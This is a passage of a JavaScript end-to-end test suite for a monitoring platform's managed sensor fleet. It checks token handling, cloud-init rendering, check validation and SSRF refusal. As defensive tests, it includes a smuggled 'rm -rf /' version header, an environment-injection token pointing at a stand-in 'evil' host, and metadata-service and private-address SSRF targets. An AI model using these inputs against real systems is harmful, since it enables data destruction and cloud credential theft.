  await pullWithVersion('bad version; rm -rf /');
  chk('a version that is not a version is ignored rather than stored',
    (await nodeRow()).agent_version === '0.4.0-rc1');
  await pullWithVersion(null);
  chk('…and a pull without the header leaves the last one alone',
    (await nodeRow()).agent_version === '0.4.0-rc1');

  const dl = await fetch(`${BASE}/v1/synthetics/agent`, { headers: { Authorization: `Bearer ${mgKey}` } });
  const script = await dl.text();
  chk('a probe key may download the agent it should be running', dl.status === 200);
  chk('…and it is the real script, not a stub', /const VERSION = '/.test(script) && script.length > 10000);
  chk('…served as javascript', /javascript/.test(dl.headers.get('content-type') || ''));
  chk('an unauthenticated caller may not', (await fetch(`${BASE}/v1/synthetics/agent`)).status === 401);
  chk('…nor one with a wrong key',
    (await fetch(`${BASE}/v1/synthetics/agent`, { headers: { Authorization: 'Bearer ocs_nope' } })).status === 401);

  // ── 12. a managed node is also a HOST AGENT ───────────────────────────────
  /* One binary, two roles. The sensor role (probe key) says how many checks ran;
   * the host role (agent token) says whether the box could have run more. Until
   * now a provisioned node only ever ran the first, so the fleet screen could
   * report a node falling behind and nothing at all about why.
   *
   * Three of these fail SILENTLY, which is why they are asserted on rows rather
   * than on a response body: a token that never reaches cloud-init gives a node
   * that boots and simply never reports (provisioning answers `{status:
   * 'provisioning'}` either way); an `agents` row left behind by a failed
   * provision or a teardown is a LIVE agent token for a machine that does not
   * exist; and a host block that renders 0 instead of null is a claim that a box
   * we have never heard from is idle. */
  const ciTok = render({ opscatUrl: 'https://opscat.io', probeKey: SKEY, agentToken: AKEY });
  chk('a token given to cloud-init reaches the unit environment',
    ciTok.includes(`OPSCAT_AGENT_TOKEN=${AKEY}`));
  chk('…alongside the sensor key, so one process serves both roles',
    ciTok.includes(`OPSCAT_PROBE_KEY=${SKEY}`) && /OPSCAT_AGENT_FLAGS=--probe/.test(ciTok));
  chk('…and a node provisioned without one is the sensor-only box this always produced',
    !ciOff.includes('OPSCAT_AGENT_TOKEN'));
  // Same class of mistake as the ssh key: this is an env FILE built by
  // interpolation, so a value with a newline writes a variable of its own.
  chk('a token that is not a token is refused rather than interpolated',
    refuses(() => providers.renderCloudInit({
      opscatUrl: 'https://opscat.io', probeKey: SKEY, agentToken: 'oca_x\nOPSCAT_URL=http://evil' })));

  const pcred = await call(su, 'POST', '/api/superadmin/platform-credentials',
    { provider: 'aws', label: 'platform-e2e', secret: { accessKeyId: 'AKIAPLATFORM', secretAccessKey: 'shh' } });
  chk('a platform credential can be stored', pcred.status === 200);

  const agentCount = async () => Number((await q.prepare('SELECT COUNT(*) c FROM agents').get()).c);
  const before = await agentCount();
  cloud.ssh.length = 0; cloud.created.length = 0; cloud.seq.length = 0;
  const mProv = await call(su, 'POST', '/api/superadmin/managed-locations',
    { city: 'Frankfurt', cc: 'DE', region: 'Europe', provider: 'aws',
      providerRegion: 'eu-central-1', credentialId: pcred.j.id });
  chk('a managed node can be provisioned', mProv.status === 200, JSON.stringify(mProv.j));
  const provId = mProv.j.id;
  const provNode = await q.prepare(`SELECT n.* FROM sensor_nodes n
    JOIN synthetic_locations l ON l.node_id = n.id WHERE l.id = ?`).get(provId);
  chk('the node is linked to a host-agent registration', !!provNode && provNode.agent_id != null);
  const provAgent = await q.prepare('SELECT * FROM agents WHERE id = ?').get(provNode.agent_id);
  chk('…which exists, in the platform org', !!provAgent && provAgent.org_id === DEFAULT_ORG_ID);
  chk('…grouped so the fleet is one thing in Assets › Agents', provAgent.grp === 'sensors');
  // agents.name is UNIQUE and two nodes in one city is the ordinary case, so the
  // node id is IN the name rather than looked up and appended on collision.
  chk('…and named for the location AND the node, which is what makes it unique',
    provAgent.name === `Sensor Frankfurt DE (node ${provNode.id})`, provAgent.name);
  chk('exactly one registration was created', (await agentCount()) === before + 1);
  // The orphan sweeper reads its region list from HERE, not from sensor_nodes —
  // that is the table it deletes from (migration 029). If this write is lost the
  // sweeper simply stops looking in the region and a leaked instance bills
  // forever, with no error anywhere; e2e-vendors asserts the reading half.
  chk('the launch recorded WHERE it launched, for the orphan sweeper',
    !!(await q.prepare(`SELECT 1 x FROM cloud_regions_used
      WHERE credential_id = ? AND region = 'eu-central-1'`).get(pcred.j.id)));

  const tokLine = /OPSCAT_AGENT_TOKEN=(oca_[a-f0-9]+)/.exec(cloud.created[0].userData);
  chk('the token reached the boot document', !!tokLine);
  // `tokLine &&` is not defensive noise: without it the mutation that drops the
  // token from cloud-init kills the RUN with a TypeError instead of failing the
  // two checks that are about it, and a harness that dies reports nothing.
  chk('…and only its HASH is at rest — the row cannot ring the node back',
    !!tokLine && provAgent.token_hash === sha256(tokLine[1]) && provAgent.token_hash !== tokLine[1]);
  // A second node in the same city must not 500 on the UNIQUE name.
  const mProv2 = await call(su, 'POST', '/api/superadmin/managed-locations',
    { city: 'Frankfurt', cc: 'DE', region: 'Europe', provider: 'aws',
      providerRegion: 'eu-central-1', credentialId: pcred.j.id });
  chk('a SECOND node in the same city provisions rather than colliding on the name',
    mProv2.status === 200, JSON.stringify(mProv2.j));

  // Break-glass SSH on the MANAGED fleet — the path the in-app wizard drives, and
  // the fleet we are actually on the hook for. It reads the PLATFORM org's
  // settings, not the acting admin's org.
  chk('with no platform key configured, no inbound rule is ensured', cloud.ssh.length === 0);
  await q.prepare(`INSERT INTO org_settings (org_id, key, value) VALUES (?, 'sensor_ssh_key', ?)
    ON CONFLICT (org_id, key) DO UPDATE SET value = excluded.value`).run(DEFAULT_ORG_ID, KEY);
  await q.prepare(`INSERT INTO org_settings (org_id, key, value) VALUES (?, 'sensor_ssh_cidrs', '91.98.197.223')
    ON CONFLICT (org_id, key) DO UPDATE SET value = excluded.value`).run(DEFAULT_ORG_ID);
  await loadSettingsCache();
  cloud.ssh.length = 0; cloud.created.length = 0; cloud.seq.length = 0;
  const mProv3 = await call(su, 'POST', '/api/superadmin/managed-locations',
    { city: 'Ireland', cc: 'IE', region: 'Europe', provider: 'aws',
      providerRegion: 'eu-west-1', credentialId: pcred.j.id });
  chk('provisioning still succeeds with break-glass SSH on', mProv3.status === 200);
  chk('the inbound rule was ensured for the managed fleet too', cloud.ssh.length === 1);
  chk('…with the PLATFORM org\'s ranges, not the acting admin\'s',
    cloud.ssh[0] && cloud.ssh[0].cidrs.join('|') === '91.98.197.223/32', String(cloud.ssh[0] && cloud.ssh[0].cidrs));
  chk('…before the instance exists', cloud.seq.join('>') === 'ssh>create', cloud.seq.join('>'));
  chk('the node was launched into that group',
    cloud.created[0] && cloud.created[0].securityGroupId === 'sg-0e2e');
  chk('and the key is in the boot document beside the agent token',
    cloud.created[0].userData.includes(KEY) && /OPSCAT_AGENT_TOKEN=oca_/.test(cloud.created[0].userData));

  // A failed provision must leave no live token behind.
  const beforeFail = await agentCount();
  cloud.failSsh = 'aws: no default VPC in ap-south-1';
  const mFail = await call(su, 'POST', '/api/superadmin/managed-locations',
    { city: 'Mumbai', cc: 'IN', region: 'Asia', provider: 'aws',
      providerRegion: 'ap-south-1', credentialId: pcred.j.id });
  cloud.failSsh = null;
  chk('a failing provision answers 502', mFail.status === 502, String(mFail.status));
  // …and records no region: an instance that was never created cannot be
  // orphaned, so a failed launch must not widen the sweeper's search.
  chk('…and records no region for a launch that never happened',
    !(await q.prepare(`SELECT 1 x FROM cloud_regions_used
      WHERE credential_id = ? AND region = 'ap-south-1'`).get(pcred.j.id)));
  chk('…and leaves NO host-agent registration behind — that would be a live token '
    + 'for a machine that does not exist', (await agentCount()) === beforeFail);

  // ── the host block the fleet screen renders ───────────────────────────────
  const detail = async (id) => (await call(su, 'GET', `/api/superadmin/managed-locations/${id}`)).j;
  const noHost = await detail(mgId);
  chk('a node provisioned before this existed reports host: null, not a block of zeroes',
    noHost.host === null);

  const d0 = await detail(provId);
  chk('a registered node has a host block', d0.host && d0.host.agentId === provNode.agent_id);
  chk('…which says it has never checked in', d0.host.reporting === false && d0.host.lastSeenAt === null);
  chk('…and reports NOTHING rather than an idle box', d0.host.cpuPct === null
    && d0.host.memPct === null && d0.host.diskPct === null && d0.host.load1 === null);

  const mNow = Math.floor(now() / 60000) * 60000;
  await q.prepare(`INSERT INTO agent_metrics (agent_id, ts, cpu_pct, load1, mem_used, mem_total,
      disk_used, disk_total) VALUES (?, ?, 12.5, 0.4, 1000, 4000, 3000, 4000)`)
    .run(provNode.agent_id, mNow - 120000);
  await q.prepare(`INSERT INTO agent_metrics (agent_id, ts, cpu_pct, load1, mem_used, mem_total,
      disk_used, disk_total) VALUES (?, ?, 73.25, 1.75, 3000, 4000, 900, 4000)`)
    .run(provNode.agent_id, mNow);
  await q.prepare('UPDATE agents SET last_seen_at = ?, version = ? WHERE id = ?')
    .run(now(), '0.4.0', provNode.agent_id);
  const d1 = await detail(provId);
  chk('the LATEST sample is the one reported, not the first row the table returns',
    d1.host.cpuPct === 73.3, String(d1.host.cpuPct));
  chk('memory is a percentage of the total, not the raw byte count', d1.host.memPct === 75);
  chk('…and the total comes with it, so the number can be read', d1.host.memTotal === 4000);
  chk('disk is its own percentage', d1.host.diskPct === 22.5, String(d1.host.diskPct));
  chk('load is reported as measured', d1.host.load1 === 1.75);
  chk('a fresh check-in reads as reporting', d1.host.reporting === true);
  chk('…and the agent version comes from the host role', d1.host.version === '0.4.0');

  await q.prepare('UPDATE agents SET last_seen_at = ? WHERE id = ?')
    .run(now() - 6 * 60 * 1000, provNode.agent_id);
  const d2 = await detail(provId);
  chk('an agent silent for six minutes is not "reporting" — the same 5 min window '
    + 'the node\'s own online flag uses', d2.host.reporting === false);
  chk('…but its last sample is still shown, with when it was taken',
    d2.host.cpuPct === 73.3 && d2.host.ts === mNow);

  // Teardown: the registration dies with the node it belongs to.
  const beforeTear = await agentCount();
  const tear = await call(su, 'DELETE', `/api/superadmin/managed-locations/${provId}`);
  chk('a managed node can be torn down', tear.status === 200, JSON.stringify(tear.j));
  chk('…and its host-agent registration goes with it', (await agentCount()) === beforeTear - 1);
  chk('…specifically THAT one',
    !(await q.prepare('SELECT 1 x FROM agents WHERE id = ?').get(provNode.agent_id)));

  // The sweeper's path: a process that died between the two writes leaves a node
  // that never got an instance id. Dropping it must drop the token too.
  const strandedAgent = Number(await q.prepare(`INSERT INTO agents
      (org_id, name, grp, token_hash, created_at) VALUES (?, 'Sensor Stranded', 'sensors', ?, ?)`)
    .insert(DEFAULT_ORG_ID, sha256('oca_' + 'b'.repeat(48)), now()));
  const strandedNode = Number(await q.prepare(`INSERT INTO sensor_nodes
      (provider, provider_region, instance_class, agent_id, status, created_at)
    VALUES ('aws', 'us-east-2', 'standard', ?, 'provisioning', ?)`)
    .insert(strandedAgent, now() - 2 * 60 * 60 * 1000));
  await require('./src/engine/reconcile').sweep();
  chk('reconcile drops a node that never came up', !(await q.prepare(
    'SELECT 1 x FROM sensor_nodes WHERE id = ?').get(strandedNode)));
  chk('…and its registration with it, rather than leaving a token nobody can trace',
    !(await q.prepare('SELECT 1 x FROM agents WHERE id = ?').get(strandedAgent)));

  // ── 13. "all agents" means the fleet that exists, not the one that will ────
  //
  // `check_locations` used an absent row set to mean "every agent, including
  // ones booked later", and the check dialog promised exactly that. So booking a
  // managed sensor attached every existing check in the org to it: a node on
  // another continent starts billing, and every uptime and latency series
  // quietly gains a vantage point, with nobody having clicked anything.
  //
  // The rows are written out on create now. Two of these are ABSENCES and they
  // are the ones that distinguish this fix from a wrong one — expanding to every
  // visible managed location regardless of booking passes everything else here
  // (measured: 160/162, and only those two go red).
  //
  // An absence is vacuous against the OLD behaviour, though: with no rows at
  // all, "does not include the unbooked one" is trivially true. What stops that
  // from reading as a pass is the check above them — "stored as explicit rows,
  // not as the absence of any" — which fails first and loudly. Measured both
  // ways: removing the expansion leaves the two absences green and takes the
  // other four with it.
  const clOf = async (id) => (await q.prepare(
    'SELECT location_id FROM check_locations WHERE check_id = ? ORDER BY location_id').all(id))
    .map((r) => Number(r.location_id));

  // Its own managed location: `mgId` was booked back in section 9, and a fixture
  // that is already in the state under test proves nothing — measured, this is
  // how the first version of these checks failed.
  const freeLoc = Number(await q.prepare(`INSERT INTO synthetic_locations
      (org_id, city, cc, kind, region, provider, visible, active, created_at)
    VALUES (NULL, 'Unbookedville', 'US', 'managed', 'North America', 'aws', 1, 1, ?)`)
    .insert(now()));

  const allChk = (await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'tcp', target: 'fleet.example:443', locationIds: [] })).j.id;
  const allLocs = await clOf(allChk);
  chk('"all agents" is stored as explicit rows, not as the absence of any',
    allLocs.length > 0, `${allLocs.length} rows`);
  chk('…covering the location the org owns', allLocs.includes(Number(locId)));
  chk('…and the managed location it HAS booked', allLocs.includes(mgId));
  chk('…but not one it has not', !allLocs.includes(freeLoc),
    `rows: ${JSON.stringify(allLocs)}`);

  await q.prepare(`INSERT INTO org_location_access (org_id, location_id, source, created_at)
    VALUES (?, ?, 'plan', ?) ON CONFLICT DO NOTHING`).run(ACME, freeLoc, now());

  chk('booking a managed sensor does NOT attach a check that already existed',
    !(await clOf(allChk)).includes(freeLoc), `rows: ${JSON.stringify(await clOf(allChk))}`);

  const laterChk = (await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'tcp', target: 'later.example:443', locationIds: [] })).j.id;
  chk('…while a check created afterwards does pick the booked sensor up',
    (await clOf(laterChk)).includes(freeLoc), `rows: ${JSON.stringify(await clOf(laterChk))}`);

  // The expansion runs before the per-id access filter, so it must not become a
  // way to name a location the caller could not have named itself.
  const pinChk = (await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'tcp', target: 'pinned.example:443', locationIds: [locId] })).j.id;
  chk('an explicit list is still taken verbatim', JSON.stringify(await clOf(pinChk))
    === JSON.stringify([Number(locId)]), `rows: ${JSON.stringify(await clOf(pinChk))}`);

  // ── 14. the agent NAME namespace ──────────────────────────────────────────
  // `agents.name` was UNIQUE across the whole table, i.e. across every tenant,
  // and the duplicate pre-check in routes/admin.js had no `org_id` either. The
  // symptom was not a subtle one: onboarding's Server Agent tab registers an
  // agent called `my-first-server`, so the FIRST organisation on an instance to
  // open that tab took the name away from every other one — every later org got
  // a 409 about a row it is not allowed to see, and the tab sat on
  // "registering agent…" forever. Fixed by migration 032 (UNIQUE (org_id, name))
  // plus the scoped lookup; these are the checks that were red before it.
  const BETA = await mkOrg('Beta-sensors', 'enterprise');
  const betaLead = await login(await mkUser('lead@beta.sensors', 'lead', BETA));
  const agentsNamed = async (orgId) => (await q.prepare(
    'SELECT COUNT(*) c FROM agents WHERE org_id = ? AND name = ?').get(orgId, 'my-first-server')).c;

  const firstAgent = await call(lead, 'POST', '/api/admin/agents', { name: 'my-first-server' });
  chk('an org registers the name onboarding uses', firstAgent.status === 200, JSON.stringify(firstAgent.j));
  chk('…and is handed a token it can install with',
    typeof firstAgent.j.token === 'string' && firstAgent.j.token.startsWith('oca_'));

  const otherOrg = await call(betaLead, 'POST', '/api/admin/agents', { name: 'my-first-server' });
  chk('ANOTHER org may use the same name — a label is not a namespace',
    otherOrg.status === 200, JSON.stringify(otherOrg.j));
  chk('…and both rows exist, one per org',
    (await agentsNamed(ACME)) === 1 && (await agentsNamed(BETA)) === 1);
  chk('…with different tokens', otherOrg.j.token !== firstAgent.j.token);

  const dupe = await call(lead, 'POST', '/api/admin/agents', { name: 'my-first-server' });
  chk('the SAME org is still refused a second time', dupe.status === 409, JSON.stringify(dupe.j));
  // A refusal is only a refusal if nothing happened: a 409 written onto a
  // response after the INSERT already landed reads identically from here.
  chk('…and the refusal wrote no second row', (await agentsNamed(ACME)) === 1);

  // ── 15. a check must have a target the probe can resolve ──────────────────
  // `isStr(target, 300)` was the whole gate, so the onboarding form's own
  // placeholder — a bare `https://` — created a live check. It is not an
  // inert row: it runs every interval, fails with `invalid url`, and the
  // uptime column then reports the endpoint as DOWN rather than the address as
  // nonsense. Refused at the write instead, where the person who typed it is.
  const checksTargeted = async (t) => (await q.prepare(
    'SELECT COUNT(*) c FROM synthetic_checks WHERE org_id = ? AND target = ?').get(ACME, t)).c;

  const bare = await call(lead, 'POST', '/api/synthetics/checks', { type: 'http', target: 'https://' });
  chk('a scheme with no host is refused', bare.status === 400, JSON.stringify(bare.j));
  chk('…and says what to type instead', /URL/i.test(String(bare.j && bare.j.error)), JSON.stringify(bare.j));
  chk('…and wrote no check', (await checksTargeted('https://')) === 0);
  chk('an empty target is refused',
    (await call(lead, 'POST', '/api/synthetics/checks', { type: 'http', target: '   ' })).status === 400);
  chk('a target with a space is refused',
    (await call(lead, 'POST', '/api/synthetics/checks', { type: 'http', target: 'https://ac me.test' })).status === 400);
  chk('a tcp port outside 1-65535 is refused',
    (await call(lead, 'POST', '/api/synthetics/checks', { type: 'tcp', target: 'db.acme.test:99999' })).status === 400);

  const good = await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'http', target: 'https://acme.test/health' });
  chk('a real URL still goes through', good.status === 200, JSON.stringify(good.j));
  chk('a single-label host is NOT rejected — `core-switch-01` is a target',
    (await call(lead, 'POST', '/api/synthetics/checks', { type: 'icmp', target: 'core-switch-01' })).status === 200);
  chk('a dns check may name its resolver',
    (await call(lead, 'POST', '/api/synthetics/checks', { type: 'dns', target: 'acme.test @ 1.1.1.1' })).status === 200);
  chk('a tcp host:port still goes through',
    (await call(lead, 'POST', '/api/synthetics/checks', { type: 'tcp', target: 'db.acme.test:5432' })).status === 200);

  // The interval the response reports is the one that was WRITTEN. A plan floor
  // silently lifting 30s to 60s while the caller prints the number it asked for
  // is the same shape as a status nobody measured — and onboarding renders this
  // value straight into its check list.
  const stored = async (id) => (await q.prepare(
    'SELECT interval_s FROM synthetic_checks WHERE id = ?').get(id)).interval_s;
  chk('the create response reports the interval it stored', good.j.intervalS === await stored(good.j.id));
  const floored = await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'http', target: 'https://acme.test/floor', intervalS: 3 });
  chk('an interval under the plan floor is raised', await stored(floored.j.id) > 3);
  chk('…and the response says the raised value, not the one asked for',
    floored.j.intervalS === await stored(floored.j.id), JSON.stringify(floored.j));

  // The edit path is the same door. Refusing only on create leaves the invalid
  // state one PATCH away, and PATCH is how a typo gets "fixed".
  const patchBad = await call(lead, 'PATCH', `/api/synthetics/checks/${good.j.id}`, { target: 'https://' });
  chk('an edit to a target with no host is refused too', patchBad.status === 400, JSON.stringify(patchBad.j));
  chk('…and the check kept the target it had',
    (await q.prepare('SELECT target FROM synthetic_checks WHERE id = ?').get(good.j.id)).target
      === 'https://acme.test/health');
  // ── 16. the canonical target, and the agent actually getting it ───────────
  //
  // §15 refuses a target that can never workList. This is the other half: a target
  // that DOES workList has to reach the Sensor Agent in a form it can fetch.
  //
  // A person types `link11.com`. That is a fine thing to monitor and it is not
  // a URL, so something has to add the scheme — and TWO things did, differently.
  // engine/synthetics.js prepended `https://`; agent/opscat-agent.js called
  // fetch(target) straight, where undici answers `TypeError: Failed to parse URL
  // from link11.com`. One check, green from Nuremberg, red from N. Virginia and
  // Los Angeles, with a message about OUR parser shown where the customer reads
  // "is my site up?".
  //
  // The check that matters is the second one. Asserting the stored value is
  // normalised tests the writer; asserting that the value THE AGENT IS HANDED
  // parses is the property that was actually violated, stated the way the agent
  // experiences it — and it stays true if the workList list ever stops serving the
  // column verbatim.
  const ownLocal = Number(await q.prepare(`INSERT INTO synthetic_locations
      (org_id, city, cc, kind, active, created_at)
    VALUES (?, 'Localville', 'DE', 'local', 1, ?)`).insert(ACME, now()));

  const schemeless = (await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'http', target: 'link11.com', locationIds: [locId] })).j.id;
  chk('a scheme-less target is stored with one', (await q.prepare(
    'SELECT target FROM synthetic_checks WHERE id = ?').get(schemeless)).target === 'https://link11.com');

  const workList = await (await fetch(`${BASE}/v1/synthetics/checks`,
    { headers: { Authorization: `Bearer ${probeKey}` } })).json();
  const servedChk = workList.find((c) => c.id === schemeless);
  let agentCanFetch = false;
  try { agentCanFetch = !!(servedChk && new URL(servedChk.target)); } catch { agentCanFetch = false; }
  chk('…and every target the Sensor Agent is handed is one it can fetch',
    agentCanFetch, `servedChk: ${servedChk && JSON.stringify(servedChk.target)}`);

  await call(lead, 'PATCH', `/api/synthetics/checks/${schemeless}`, { target: 'lynk.run' });
  chk('an edit is canonicalised the same way — the edit path is not a way around it',
    (await q.prepare('SELECT target FROM synthetic_checks WHERE id = ?').get(schemeless)).target
      === 'https://lynk.run');

  // ── runNow: a new check carries a verdict, not an empty bar ────────────────
  const synth = require('./src/engine/synthetics');
  const realHttp = synth.RUNNERS.http;
  synth.RUNNERS.http = async () => ({ ok: true, latency: 7, meta: { status: 200 } });
  try {
    const resultsOf = async (id) => (await q.prepare(
      'SELECT COUNT(*) c FROM synthetic_results WHERE check_id = ?').get(id)).c;

    const eager = (await call(lead, 'POST', '/api/synthetics/checks',
      { type: 'http', target: 'https://eager.example', locationIds: [ownLocal], runNow: true })).j;
    chk('runNow reports that it ran', eager.ran === true);
    chk('…and the result is already there when the create returns — no tick waited on',
      (await resultsOf(eager.id)) === 1, `${await resultsOf(eager.id)} rows`);

    const lazy = (await call(lead, 'POST', '/api/synthetics/checks',
      { type: 'http', target: 'https://lazy.example', locationIds: [ownLocal] })).j;
    chk('…while leaving it out runs nothing', lazy.ran === false);
    chk('…and writes no result', (await resultsOf(lazy.id)) === 0, `${await resultsOf(lazy.id)} rows`);

    // The honest null: nothing local to run means nothing is invented.
    const remoteOnly = (await call(lead, 'POST', '/api/synthetics/checks',
      { type: 'http', target: 'https://remote.example', locationIds: [locId], runNow: true })).j;
    chk('a check assigned to remote agents only reports that nothing ran locally',
      remoteOnly.ran === false);
    chk('…rather than inventing a result from a probe it does not run on',
      (await resultsOf(remoteOnly.id)) === 0);
  } finally { synth.RUNNERS.http = realHttp; }

  await managedPublicOnly({ ACME, su, lead, credId, mgId, mgKey, locId, probeKey });

  report();
}

/* ── 17. a MANAGED Sensor Agent probes the public internet only ────────────────
 *
 * A managed node is OURS — it runs in OpsCat's cloud account and serves every
 * tenant who booked its location. Pointed at 169.254.169.254, the VPC's 10/8 or
 * its own loopback, a tenant's check was a request-forgery primitive into that
 * account, and the result row (status, latency, answers) the channel the answer
 * left through. The server refused private targets for its OWN prober; the
 * remote agent had no such rule.
 *
 * Three layers, each asserted on its own:
 *   a) the AGENT (0.8.0) refuses them when it is managed — the only layer that
 *      can judge a NAME, because only the box knows what the name resolves to
 *      there. Driven as the REAL binary in a child process against a control
 *      plane this harness hosts, with a preload that answers DNS for a handful
 *      of test names (the agent file itself is unmodified);
 *   b) the SERVER never hands a managed node a literal private target, records
 *      why, and drops a result for one that an older agent still reports;
 *   c) the ROUTE refuses pinning such a check to a managed location.
 *
 * Every refusal is asserted with its ABSENCE half: the loopback stub counted no
 * request, no connection, no datagram. "It said refused" is also what a guard
 * that fires after the connection would say.
 *
 * NOT covered, stated plainly: a redirect from a PUBLIC host into private space
 * on a managed node. A public host cannot be built hermetically. What is
 * asserted instead is that the agent follows NO redirect at all (tenant run, a
 * 302 between two stubs — the second never hears from it), which is what makes
 * the managed case safe: there is no second hop to refuse. ping and traceroute
 * are not installed everywhere this runs, so for icmp/traceroute only the
 * refusal is asserted — it happens before either program would start. */
async function managedPublicOnly({ ACME, su, lead, credId, mgId, mgKey, locId, probeKey }) {
  const http = require('http');
  const net = require('net');
  const dgram = require('dgram');
  const { spawn } = require('child_process');
  const ssrf = require('./src/lib/ssrf');
  const AGENT = path.join(__dirname, '..', 'agent', 'opscat-agent.js');
  const agentSrc = fs.readFileSync(AGENT, 'utf8');
  const agentMod = require(AGENT);
  const PRIVATE_REFUSED = (/const PRIVATE_REFUSED = '([^']+)'/.exec(agentSrc) || [])[1];
  const RESOLVER_REFUSED = (/const RESOLVER_REFUSED = '([^']+)'/.exec(agentSrc) || [])[1];

  // ── 17a. the agent's copy of the address rule is the server's ──────────────
  // The agent is downloaded on its own and cannot require lib/ssrf.js, so the
  // rule exists twice. Two copies drift; this is what notices.
  const corpus = ['127.0.0.1', '127.255.1.2', '10.0.0.5', '10.255.255.255', '172.16.0.1', '172.31.9.9',
    '172.32.0.1', '192.168.1.1', '169.254.169.254', '169.254.169.253', '100.64.0.1', '100.127.255.254',
    '0.0.0.0', '198.18.0.1', '224.0.0.1', '255.255.255.255', '192.0.0.8', '192.88.99.1',
    '8.8.8.8', '1.1.1.1', '192.0.2.10', '203.0.113.7', '93.184.216.34',
    '::', '::1', '::ffff:127.0.0.1', '::ffff:7f00:1', '::ffff:8.8.8.8', '64:ff9b::a00:1', '64:ff9b::808:808',
    '2002:a00:1::', '2002:808:808::', 'fe80::1', 'fe80::1%eth0', 'fc00::1', 'fd12:3456::1', 'ff02::1',
    '2001::1', '2001:db8::1', '2606:4700:4700::1111', '2a00:1450:4001::200e', 'not-an-ip', '', '1.2.3'];
  const drift = corpus.filter((ip) => agentMod.isPrivateAddress(ip) !== ssrf.isPrivateAddress(ip));
  chk('the agent judges every address exactly as the server does', drift.length === 0, drift.join(' '));
  chk('…and the table is not one-sided (both answers occur)',
    corpus.some((ip) => agentMod.isPrivateAddress(ip)) && corpus.some((ip) => !agentMod.isPrivateAddress(ip)));
  chk('the agent states its refusal reason in words', !!PRIVATE_REFUSED && /managed sensor/.test(PRIVATE_REFUSED));

  // ── 17b. cloud-init: who is told, and that the new binary can ever land ────
  const render = (opts) => {
    try { return providers.renderCloudInit(opts); } catch (e) { return `RENDER THREW: ${e.message}`; }
  };
  const ciManaged = render({ opscatUrl: 'https://opscat.io', probeKey: SKEY, publicOnly: true });
  const ciByo = render({ opscatUrl: 'https://opscat.io', probeKey: SKEY });
  chk('a managed node\'s environment says public targets only',
    ciManaged.includes('\n      OPSCAT_PROBE_PUBLIC_ONLY=1\n'));
  chk('…a BYO node\'s does not — probing its own network is the customer\'s business',
    !ciByo.includes('OPSCAT_PROBE_PUBLIC_ONLY'));
  chk('…and only a literal true turns it on', !render({ opscatUrl: 'https://opscat.io', probeKey: SKEY,
    publicOnly: '1' }).includes('OPSCAT_PROBE_PUBLIC_ONLY'));
  /* Self-update rewrites the agent's own file. Under ProtectSystem=strict, as
   * the `opscat` user, in a root-owned directory, that write cannot succeed —
   * so every node kept the binary it booted with, and this fix would never have
   * reached one by itself. Both halves are needed: the mount AND the owner. */
  chk('the unit may write the agent\'s own directory (self-update)',
    /ProtectSystem=strict\n\s+ReadWritePaths=\/opt\/opscat-agent\n/.test(ciByo));
  chk('…and the agent user owns it', /chown -R opscat:opscat \/opt\/opscat-agent\n/.test(ciByo));
  chk('…after the download, not before it',
    ciByo.indexOf('chown -R opscat') > ciByo.indexOf('-o /opt/opscat-agent/opscat-agent.js'));

  cloud.created.length = 0; cloud.ssh.length = 0; cloud.seq.length = 0;
  const pcred = (await q.prepare("SELECT id FROM cloud_credentials WHERE org_id IS NULL AND provider = 'aws'").get());
  const mProv = await call(su, 'POST', '/api/superadmin/managed-locations',
    { city: 'Zurich', cc: 'CH', region: 'Europe', provider: 'aws',
      providerRegion: 'eu-central-2', credentialId: pcred && pcred.id });
  chk('a managed node provisions', mProv.status === 200, JSON.stringify(mProv.j));
  chk('…and boots knowing it is public-only',
    !!cloud.created[0] && cloud.created[0].userData.includes('OPSCAT_PROBE_PUBLIC_ONLY=1'));
  cloud.created.length = 0;
  const bProv = await call(lead, 'POST', '/api/synthetics/locations/provision',
    { provider: 'aws', region: 'us-east-2', credentialId: credId });
  chk('a tenant\'s BYO node provisions', bProv.status === 200, JSON.stringify(bProv.j));
  chk('…and boots WITHOUT the rule',
    !!cloud.created[0] && !cloud.created[0].userData.includes('OPSCAT_PROBE_PUBLIC_ONLY'));

  // ── 17c. the route: a private literal cannot be pinned to a managed location
  const countChecks = async (t) => Number((await q.prepare(
    'SELECT COUNT(*) c FROM synthetic_checks WHERE target = ?').get(t)).c);
  const pinsOf = async (id) => (await q.prepare(
    'SELECT location_id FROM check_locations WHERE check_id = ? ORDER BY location_id').all(id))
    .map((r) => Number(r.location_id));

  const refusedCreate = await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'http', target: 'http://169.254.169.254/latest/meta-data/', locationIds: [mgId] });
  chk('pinning a metadata-service check to a managed location is a 400', refusedCreate.status === 400,
    JSON.stringify(refusedCreate.j));
  chk('…that says why', /managed Sensor Agent/.test(String(refusedCreate.j && refusedCreate.j.error)));
  chk('…and wrote no check', (await countChecks('http://169.254.169.254/latest/meta-data/')) === 0);
  const sneaky = [
    ['icmp', '2130706433'],                   // 127.0.0.1 to ping and to the socket
    ['tcp', '[::ffff:a00:5]:22'],             // 10.0.0.5 in an IPv6 costume
    ['dns', 'acme.test @ 10.0.0.2'],          // the VPC resolver
  ];
  for (const [type, target] of sneaky) {
    // eslint-disable-next-line no-await-in-loop
    const r = await call(lead, 'POST', '/api/synthetics/checks', { type, target, locationIds: [mgId] });
    // eslint-disable-next-line no-await-in-loop
    chk(`…as is ${type} ${target}`, r.status === 400 && (await countChecks(target)) === 0, `${r.status}`);
  }
  const ownPriv = await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'tcp', target: '10.0.0.5:5432', locationIds: [locId] });
  chk('the same private target on the org\'s OWN sensor is fine — that is what it is for',
    ownPriv.status === 200, JSON.stringify(ownPriv.j));
  const allPriv = await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'tcp', target: '10.0.0.6:5432', locationIds: [] });
  chk('"all agents" with a private target is accepted', allPriv.status === 200, JSON.stringify(allPriv.j));
  const allPins = allPriv.j ? await pinsOf(allPriv.j.id) : [];
  chk('…and means the org\'s own agents', allPins.includes(Number(locId)), JSON.stringify(allPins));
  chk('…but no managed one', !allPins.includes(mgId)
    && (await q.prepare(`SELECT COUNT(*) c FROM check_locations cl JOIN synthetic_locations l ON l.id = cl.location_id
